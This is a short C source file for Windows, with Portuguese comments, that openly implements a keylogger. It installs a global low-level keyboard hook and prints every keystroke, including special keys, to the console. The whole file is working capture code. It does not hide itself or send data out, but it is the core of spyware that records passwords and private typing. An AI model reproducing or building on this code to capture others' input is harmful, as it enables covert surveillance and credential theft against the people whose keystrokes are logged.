#include <windows.h>
#include <stdio.h>



DWORD ultima_tecla = 0;

LRESULT CALLBACK hook_proc(int code, WPARAM wParam, LPARAM lParam)
{
    if (code >= 0)
    {
        KBDLLHOOKSTRUCT *pkey = (KBDLLHOOKSTRUCT *)lParam;

        if (wParam == WM_KEYDOWN || wParam == WM_SYSKEYDOWN)
        {
            if (pkey->vkCode != ultima_tecla)
            {
                ultima_tecla = pkey->vkCode;

                switch (pkey->vkCode)
                {
                    case VK_BACK:
                        printf("[APAGAR]");
                        break;
                    case VK_RETURN:
                        printf("[ENTER]\n");
                        break;
                    case VK_SPACE:
                        printf(" ");
                        break;
                    case VK_LSHIFT:
                    case VK_RSHIFT:
                        printf("[SHIFT]");
                        break;
                    default:
                        printf("%c", pkey->vkCode);
                        break;
                }
                fflush(stdout);
            }
        }
        else if (wParam == WM_KEYUP || wParam == WM_SYSKEYUP)
        {
            if (pkey->vkCode == ultima_tecla)
            {
                ultima_tecla = 0;
            }
        }
    }

    return CallNextHookEx(NULL, code, wParam, lParam);
}

int main()
{
    printf("Keylloger on\n");
    HHOOK hhook = SetWindowsHookExA(WH_KEYBOARD_LL, hook_proc, NULL, 0);
    if(hhook == NULL)
        printf("hook wasn't installed\n");
    printf("hook was installed\n");

        //loop masivo de mensagem
    MSG msg;
    while( (GetMessage(&msg, NULL, 0, 0)) != 0)
    {
        TranslateMessage(&msg);
        DispatchMessage(&msg);
    }
}
